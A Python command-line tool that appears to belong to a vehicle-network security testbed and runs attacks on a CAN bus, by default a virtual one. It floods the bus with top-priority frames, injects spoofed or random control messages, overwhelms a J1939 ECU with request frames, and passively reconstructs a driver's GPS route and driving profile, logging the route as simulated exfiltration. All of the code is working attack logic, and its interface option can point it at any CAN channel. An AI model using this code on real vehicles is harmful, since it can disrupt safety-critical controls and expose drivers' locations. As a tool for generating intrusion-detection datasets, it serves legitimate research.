import argparse
import can
import json
import sys
import time
import random

import cantools

from attacks.reverse_engineering import FEATURE_CAN_ID_PAYLOAD_MAPPER
from attacks.request_overwhelming import (
    REQUESTABLE_PGNS,
    DEFAULT_PRIORITY,
    DEFAULT_SOURCE_ADDRESS,
    DEFAULT_DEST_ADDRESS,
    build_request_id,
    build_request_payload,
    resolve_pgn,
)
from attacks.privacy_leakage import (
    LOCATION_MESSAGE,
    LOCATION_LAT_SIGNAL,
    LOCATION_LON_SIGNAL,
    BEHAVIOR_SIGNALS,
    haversine_m,
)
from can_network import VCAN_CHANNEL, VCAN_ATTACKER_CHANNEL, CAN_INTERFACE

# ---------------------------------------------------------------------------
# Live status display
# ---------------------------------------------------------------------------

_RESET  = "\033[0m"
_RED    = "\033[91m"
_GREEN  = "\033[92m"
_YELLOW = "\033[93m"
_CYAN   = "\033[96m"
_DIM    = "\033[2m"
_SEP    = _DIM + "\u2500" * 44 + _RESET

_status_lines = 0


def _print_status(attack_type: str, feature: str, sent: int, rate: float, last_msg: can.Message):
    global _status_lines
    data_str = " ".join(f"{b:02X}" for b in last_msg.data)
    lines = [
        _SEP,
        f"Attack type : {_RED}{attack_type}{_RESET}",
        f"Feature     : {_YELLOW}{feature}{_RESET}",
        f"Sent        : {_CYAN}{sent}{_RESET}",
        f"Rate        : {_CYAN}{rate:.2f} msg/s{_RESET}",
        f"Last msg    : ID={_CYAN}0x{last_msg.arbitration_id:03X}{_RESET}"
        f"  DLC={last_msg.dlc}"
        f"  DATA={_CYAN}{data_str}{_RESET}",
        _SEP,
    ]
    if _status_lines > 0:
        sys.stdout.write(f"\033[{_status_lines}A")
        for _ in range(_status_lines):
            sys.stdout.write("\033[2K\n")
        sys.stdout.write(f"\033[{_status_lines}A")
    sys.stdout.write("\n".join(lines) + "\n")
    sys.stdout.flush()
    _status_lines = len(lines)


# ---------------------------------------------------------------------------
# Attack functions
# ---------------------------------------------------------------------------

def denial_of_service_func(bus, period: float):
    """Flood the CAN bus with high-priority empty frames at the given period."""
    sent = 0
    t0 = time.monotonic()
    while True:
        msg = can.Message(arbitration_id=0x000, data=[0x00, 0x00, 0x00, 0x00, 0x00, 0x00], is_extended_id=False)
        bus.send(msg)
        sent += 1
        elapsed = time.monotonic() - t0 or 1e-9
        _print_status("Denial of Service", "0x000", sent, sent / elapsed, msg)
        time.sleep(period)


def fuzzy_attack_func(bus):
    """Send random known-valid CAN messages at random intervals."""
    known_attacks = list(FEATURE_CAN_ID_PAYLOAD_MAPPER.keys())
    sent = 0
    t0 = time.monotonic()
    while True:
        sleep_time = random.uniform(0.5, 1.0)
        attack = random.choice(known_attacks)
        feature = FEATURE_CAN_ID_PAYLOAD_MAPPER[attack]
        msg = can.Message(arbitration_id=feature['id'], data=feature['payload'], is_extended_id=False)
        bus.send(msg)
        sent += 1
        elapsed = time.monotonic() - t0 or 1e-9
        _print_status("Fuzzy", attack, sent, sent / elapsed, msg)
        time.sleep(sleep_time)


def spoofing_attacks_func(bus, feature: str, period: float):
    """Continuously inject a spoofed CAN message for the given feature."""
    selected_feature = FEATURE_CAN_ID_PAYLOAD_MAPPER[feature]
    sent = 0
    t0 = time.monotonic()
    while True:
        msg = can.Message(arbitration_id=selected_feature['id'], data=selected_feature['payload'], is_extended_id=False)
        bus.send(msg)
        sent += 1
        elapsed = time.monotonic() - t0 or 1e-9
        _print_status("Spoofing", feature, sent, sent / elapsed, msg)
        time.sleep(period)


def _fmt_value(value):
    """Compact formatting for decoded signal values (floats get 4 decimals)."""
    if isinstance(value, float):
        return f"{value:.4f}"
    return str(value)


def request_overwhelming_func(bus, requested_pgn: int, dest_addr: int,
                              source_addr: int, priority: int, period: float):
    """Request Overwhelming attack (Availability).

    Floods a victim ECU with J1939 Request frames (29-bit extended ID). Each cheap
    request forces the victim to assemble and broadcast the requested PGN, so repeating
    the request as fast as possible keeps the victim busy answering and misses the
    deadlines of its main function. It exploits the J1939 request-response protocol.
    """
    arbitration_id = build_request_id(priority, dest_addr, source_addr)
    payload = build_request_payload(requested_pgn)
    feature = (
        f"PGN 0x{requested_pgn:04X} SA=0x{source_addr:02X} DA=0x{dest_addr:02X}"
    )

    sent = 0
    t0 = time.monotonic()
    while True:
        msg = can.Message(arbitration_id=arbitration_id, data=payload, is_extended_id=True)
        bus.send(msg)
        sent += 1
        elapsed = time.monotonic() - t0 or 1e-9
        _print_status("Request Overwhelming", feature, sent, sent / elapsed, msg)
        time.sleep(period)


def _print_surveillance_status(stats: dict, id_to_name: dict, total: int,
                               elapsed: float, log_path, top: int = 15):
    """Render the live traffic-analysis map for the Communication Surveillance attack."""
    global _status_lines
    distinct = len(stats)
    unknown = sum(1 for arb in stats if arb not in id_to_name)
    lines = [
        _SEP,
        f"Attack type : {_RED}Communication Surveillance{_RESET}  {_DIM}(passive){_RESET}",
        f"Frames seen : {_CYAN}{total}{_RESET}   "
        f"Distinct IDs: {_CYAN}{distinct}{_RESET}   "
        f"Unknown IDs : {(_RED if unknown else _CYAN)}{unknown}{_RESET}",
    ]
    if log_path is not None:
        lines.append(f"Capture log : {_YELLOW}{log_path}{_RESET}")
    lines.append(f"{_DIM}{'ID':>9}  {'NAME':<16}{'COUNT':>8}{'dt(ms)':>9}  LAST DATA{_RESET}")

    ordered = sorted(stats.items(), key=lambda kv: kv[1]["count"], reverse=True)
    for arb, s in ordered[:top]:
        name = id_to_name.get(arb, _RED + "unknown" + _RESET)
        name_plain = id_to_name.get(arb, "unknown")
        pad = " " * max(0, 16 - len(name_plain))
        if s["count"] > 1 and s["last"] > s["first"]:
            mean_dt = (s["last"] - s["first"]) / (s["count"] - 1) * 1000.0
            dt_str = f"{mean_dt:8.1f}"
        else:
            dt_str = f"{'—':>8}"
        data_str = " ".join(f"{b:02X}" for b in s["data"])
        id_str = f"0x{arb:08X}" if s["extended"] else f"0x{arb:03X}"
        lines.append(f"{_CYAN}{id_str:>9}{_RESET}  {name}{pad}{_CYAN}{s['count']:>8}{_RESET}{dt_str}  {_DIM}{data_str}{_RESET}")
    lines.append(_SEP)

    if _status_lines > 0:
        sys.stdout.write(f"\033[{_status_lines}A")
        for _ in range(_status_lines):
            sys.stdout.write("\033[2K\n")
        sys.stdout.write(f"\033[{_status_lines}A")
    sys.stdout.write("\n".join(lines) + "\n")
    sys.stdout.flush()
    _status_lines = len(lines)


def communication_surveillance_func(bus, dbc_path=None, log_path=None):
    """C1. Communication Surveillance attack (Confidentiality — C1).

    Passively monitors the entire bus and builds a live traffic-analysis map: per CAN
    ID, how many frames were seen, their mean inter-arrival time, and the last payload.
    Even without decoding semantics, this metadata fingerprints the network — which
    ECUs are active, their cadence, and when event messages appear. When ``log_path``
    is given, every observed frame is recorded, simulating a full bus capture.
    """
    id_to_name = {}
    if dbc_path:
        try:
            db = cantools.database.load_file(dbc_path)
            id_to_name = {m.frame_id: m.name for m in db.messages}
        except Exception:
            id_to_name = {}

    stats = {}
    total = 0
    log_file = open(log_path, "a", encoding="utf-8") if log_path else None
    t0 = time.monotonic()
    last_refresh = 0.0
    try:
        while True:
            msg = bus.recv(timeout=0.5)
            now = time.monotonic()
            if msg is not None:
                total += 1
                s = stats.get(msg.arbitration_id)
                if s is None:
                    stats[msg.arbitration_id] = {
                        "count": 1, "first": msg.timestamp, "last": msg.timestamp,
                        "dlc": msg.dlc, "data": bytes(msg.data),
                        "extended": bool(msg.is_extended_id),
                    }
                else:
                    s["count"] += 1
                    s["last"] = msg.timestamp
                    s["dlc"] = msg.dlc
                    s["data"] = bytes(msg.data)
                if log_file is not None:
                    id_str = f"0x{msg.arbitration_id:08X}" if msg.is_extended_id else f"0x{msg.arbitration_id:03X}"
                    log_file.write(json.dumps({
                        "timestamp": msg.timestamp,
                        "arbitration_id": id_str,
                        "name": id_to_name.get(msg.arbitration_id),
                        "dlc": msg.dlc,
                        "data": " ".join(f"{b:02X}" for b in msg.data),
                    }) + "\n")
                    log_file.flush()
            # Throttle the live table so a busy bus does not flood the terminal.
            if now - last_refresh >= 0.25:
                _print_surveillance_status(stats, id_to_name, total, now - t0, log_path)
                last_refresh = now
    finally:
        if log_file is not None:
            log_file.close()


def _print_privacy_status(track, distance_m, bbox, behavior, received, log_path):
    """Render the reconstructed privacy profile for the Privacy Leakage attack."""
    global _status_lines
    lines = [
        _SEP,
        f"Attack type : {_RED}Privacy Leakage{_RESET}  {_DIM}(passive){_RESET}",
        f"Frames seen : {_CYAN}{received}{_RESET}   GPS fixes: {_CYAN}{len(track)}{_RESET}",
    ]
    if log_path is not None:
        lines.append(f"Exfil track : {_YELLOW}{log_path}{_RESET}")

    lines.append(f"{_YELLOW}LOCATION{_RESET}")
    if track:
        first = track[0]
        last = track[-1]
        lines.append(f"  {_DIM}start   {_RESET}: {_GREEN}{first[1]:.5f}, {first[2]:.5f}{_RESET}")
        lines.append(f"  {_DIM}current {_RESET}: {_GREEN}{last[1]:.5f}, {last[2]:.5f}{_RESET}")
        lines.append(f"  {_DIM}distance{_RESET}: {_GREEN}{distance_m/1000.0:.3f} km{_RESET}")
        if None not in bbox:
            lines.append(f"  {_DIM}bbox    {_RESET}: "
                         f"lat [{bbox[0]:.5f}, {bbox[2]:.5f}]  lon [{bbox[1]:.5f}, {bbox[3]:.5f}]")
    else:
        lines.append(f"  {_DIM}no GPS fixes captured yet{_RESET}")

    if behavior:
        lines.append(f"{_YELLOW}DRIVER PROFILE{_RESET}")
        for label, agg in behavior.items():
            avg = agg["sum"] / agg["count"] if agg["count"] else 0
            lines.append(f"  {_DIM}{label:<9}{_RESET}: "
                         f"last={_GREEN}{_fmt_value(agg['last'])}{_RESET} "
                         f"min={_fmt_value(agg['min'])} max={_fmt_value(agg['max'])} "
                         f"avg={_fmt_value(avg)} n={agg['count']}")
    lines.append(_SEP)

    if _status_lines > 0:
        sys.stdout.write(f"\033[{_status_lines}A")
        for _ in range(_status_lines):
            sys.stdout.write("\033[2K\n")
        sys.stdout.write(f"\033[{_status_lines}A")
    sys.stdout.write("\n".join(lines) + "\n")
    sys.stdout.flush()
    _status_lines = len(lines)


def privacy_leakage_func(bus, dbc_path, log_path=None):
    """C2. Privacy Leakage attack (Confidentiality — C2).

    Passively accumulates decoded sensitive readings over time to reconstruct private
    information about the driver: the GPS trajectory (route, distance travelled, area)
    and a behaviour profile built from the control inputs. When ``log_path`` is given,
    each GPS fix is appended as a JSON line, simulating exfiltration of the route.
    """
    db = cantools.database.load_file(dbc_path)
    name_to_id = {m.name: m.frame_id for m in db.messages}
    location_id = name_to_id.get(LOCATION_MESSAGE)
    behavior_ids = {name_to_id[name]: name for name in BEHAVIOR_SIGNALS if name in name_to_id}

    track = []
    distance_m = 0.0
    bbox = [None, None, None, None]  # min_lat, min_lon, max_lat, max_lon
    behavior = {}
    received = 0
    log_file = open(log_path, "a", encoding="utf-8") if log_path else None
    try:
        while True:
            msg = bus.recv(timeout=0.5)
            if msg is None:
                _print_privacy_status(track, distance_m, bbox, behavior, received, log_path)
                continue
            received += 1

            if location_id is not None and msg.arbitration_id == location_id:
                try:
                    decoded = db.decode_message(msg.arbitration_id, msg.data)
                except Exception:
                    continue
                lat = decoded.get(LOCATION_LAT_SIGNAL)
                lon = decoded.get(LOCATION_LON_SIGNAL)
                if lat is None or lon is None:
                    continue
                if track:
                    distance_m += haversine_m(track[-1][1], track[-1][2], lat, lon)
                track.append((msg.timestamp, lat, lon))
                bbox[0] = lat if bbox[0] is None else min(bbox[0], lat)
                bbox[1] = lon if bbox[1] is None else min(bbox[1], lon)
                bbox[2] = lat if bbox[2] is None else max(bbox[2], lat)
                bbox[3] = lon if bbox[3] is None else max(bbox[3], lon)
                if log_file is not None:
                    log_file.write(json.dumps({
                        "timestamp": msg.timestamp,
                        "lat": lat, "lon": lon,
                        "distance_m": round(distance_m, 2),
                    }) + "\n")
                    log_file.flush()

            elif msg.arbitration_id in behavior_ids:
                name = behavior_ids[msg.arbitration_id]
                try:
                    decoded = db.decode_message(msg.arbitration_id, msg.data)
                except Exception:
                    continue
                for signal_name, label in BEHAVIOR_SIGNALS[name]:
                    if signal_name not in decoded:
                        continue
                    value = decoded[signal_name]
                    agg = behavior.get(label)
                    if agg is None:
                        behavior[label] = {"min": value, "max": value, "last": value,
                                           "sum": value, "count": 1}
                    else:
                        agg["min"] = min(agg["min"], value)
                        agg["max"] = max(agg["max"], value)
                        agg["last"] = value
                        agg["sum"] += value
                        agg["count"] += 1

            _print_privacy_status(track, distance_m, bbox, behavior, received, log_path)
    finally:
        if log_file is not None:
            log_file.close()


def main():
    print("CAN network attacks CLI")
    spoofing_attacks = list(FEATURE_CAN_ID_PAYLOAD_MAPPER.keys())
    other_attacks = ["fuzzy", "denial_of_service", "request_overwhelming",
                     "communication_surveillance", "privacy_leakage"]
    available_features = [*spoofing_attacks, *other_attacks]

    # Passive attacks only listen; they read the victim bus (vcan0) by default.
    passive_attacks = {"communication_surveillance", "privacy_leakage"}

    parser = argparse.ArgumentParser(
        description="Perform CAN network attacks.",
        epilog="Attacker frames are sent on vcan1 (default), which bridges to vcan0 via vxcan/can-gw so candump marks them as 'R' (received) for labeled datasets. "
               "The passive 'communication_surveillance' and 'privacy_leakage' attacks instead listen on vcan0 by default.",
    )
    parser.add_argument("--feature", choices=available_features, help="Feature/attack to run")
    parser.add_argument("--period", type=float, default=0.1, help="Period between messages in seconds")
    parser.add_argument("--vcan", default=VCAN_ATTACKER_CHANNEL, help=f"CAN interface for the attacker bus (default: {VCAN_ATTACKER_CHANNEL})")
    parser.add_argument("--dbc", default="data/carla.dbc",
                        help="passive attacks only: path to the DBC used to decode/name frames (default: data/carla.dbc).")
    parser.add_argument("--log-file", default=None,
                        help="passive attacks only: append captured data as JSON lines to this file (exfiltration demo).")
    parser.add_argument("--pgn", default="engine_temperature",
                        help="request_overwhelming only: PGN to request from the victim — a catalog name "
                             f"{sorted(REQUESTABLE_PGNS.keys())} or a number (e.g. 65262 or 0xFEEE).")
    parser.add_argument("--dest-addr", type=lambda v: int(v, 0), default=DEFAULT_DEST_ADDRESS,
                        help=f"request_overwhelming only: victim (destination) J1939 address (default: 0x{DEFAULT_DEST_ADDRESS:02X}).")
    parser.add_argument("--source-addr", type=lambda v: int(v, 0), default=DEFAULT_SOURCE_ADDRESS,
                        help=f"request_overwhelming only: attacker (source) J1939 address (default: 0x{DEFAULT_SOURCE_ADDRESS:02X}).")
    parser.add_argument("--priority", type=lambda v: int(v, 0), default=DEFAULT_PRIORITY,
                        help=f"request_overwhelming only: J1939 priority 0-7 (default: {DEFAULT_PRIORITY}).")

    args = parser.parse_args()
    if not args.feature:
        print("No feature specified. Use --feature to select a feature.")
        return
    if args.feature not in available_features:
        print(f"Feature '{args.feature}' is not available. Choose from {available_features}.")
        return

    # Passive attacks must read the victim bus (vcan0); the injection attacks transmit
    # on the attacker bus (vcan1) by default.
    channel = args.vcan
    if args.feature in passive_attacks and args.vcan == VCAN_ATTACKER_CHANNEL:
        channel = VCAN_CHANNEL
    bus = can.interface.Bus(channel=channel, interface=CAN_INTERFACE)

    try:
        if args.feature == "fuzzy":
            print(f"Starting fuzzy attack…\n")
            fuzzy_attack_func(bus)
        elif args.feature == "denial_of_service":
            print(f"Starting denial-of-service attack (period={args.period}s)…\n")
            denial_of_service_func(bus, args.period)
        elif args.feature == "request_overwhelming":
            requested_pgn = resolve_pgn(args.pgn)
            print(f"Starting request overwhelming attack — requesting PGN 0x{requested_pgn:04X} "
                  f"from 0x{args.dest_addr:02X} (period={args.period}s)…\n")
            request_overwhelming_func(bus, requested_pgn, args.dest_addr,
                                      args.source_addr, args.priority, args.period)
        elif args.feature == "communication_surveillance":
            print(f"Starting communication surveillance on '{channel}' (passive)…\n")
            communication_surveillance_func(bus, args.dbc, args.log_file)
        elif args.feature == "privacy_leakage":
            print(f"Starting privacy leakage on '{channel}' (passive)…\n")
            privacy_leakage_func(bus, args.dbc, args.log_file)
        else:
            print(f"Starting spoofing attack on '{args.feature}' (period={args.period}s)…\n")
            spoofing_attacks_func(bus, args.feature, args.period)
    except KeyboardInterrupt:
        print("\nAttack stopped by user.")
    except Exception as e:
        print(f"An error occurred: {e}")

if __name__ == "__main__":
    main()
